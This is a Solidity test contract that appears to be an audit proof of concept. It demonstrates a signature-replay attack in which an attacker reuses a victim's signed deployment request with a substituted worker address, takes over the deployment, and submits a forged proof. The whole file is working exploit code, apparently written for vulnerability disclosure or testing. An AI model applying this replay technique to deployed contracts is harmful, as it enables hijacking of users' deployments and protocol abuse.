// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L10_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        uint256 tokenId = 42;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupNFT(victim, tokenId);

        vm.prank(attacker);
        blueprint.setWorkerPublicKey("malicious-worker-key");

        string memory proposal = "base64Proposal";
        string memory serverURL = "app.crestal.network";
        bytes memory sig = _sign(pk, proposal, serverURL);

        bytes32 requestID = _replay(victim, attacker, proposal, serverURL, sig, tokenId);
        (, address assignedWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(assignedWorker, attacker, "attacker not assigned as worker");

        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "malicious-proof");
        assertEq(
            keccak256(bytes(blueprint.getDeploymentProof(requestID))),
            keccak256(bytes("malicious-proof")),
            "attacker could not submit proof"
        );
    }

    function _setupNFT(address victim, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        nft.mint(victim, tokenId);
        blueprint.setNFTContractAddress(address(nft));
    }

    function _sign(uint256 pk, string memory proposal, string memory serverURL)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _replay(
        address victim,
        address attacker,
        string memory proposal,
        string memory serverURL,
        bytes memory sig,
        uint256 tokenId
    ) private returns (bytes32) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            projectId,
            proposal,
            attacker,
            serverURL,
            sig,
            tokenId
        );
        bool ok = _bypass("substitutePrivateWorker", address(blueprint), data);
        assertTrue(ok, "signature replay with substituted worker failed");
        return blueprint.getLatestDeploymentRequestID(victim);
    }
}

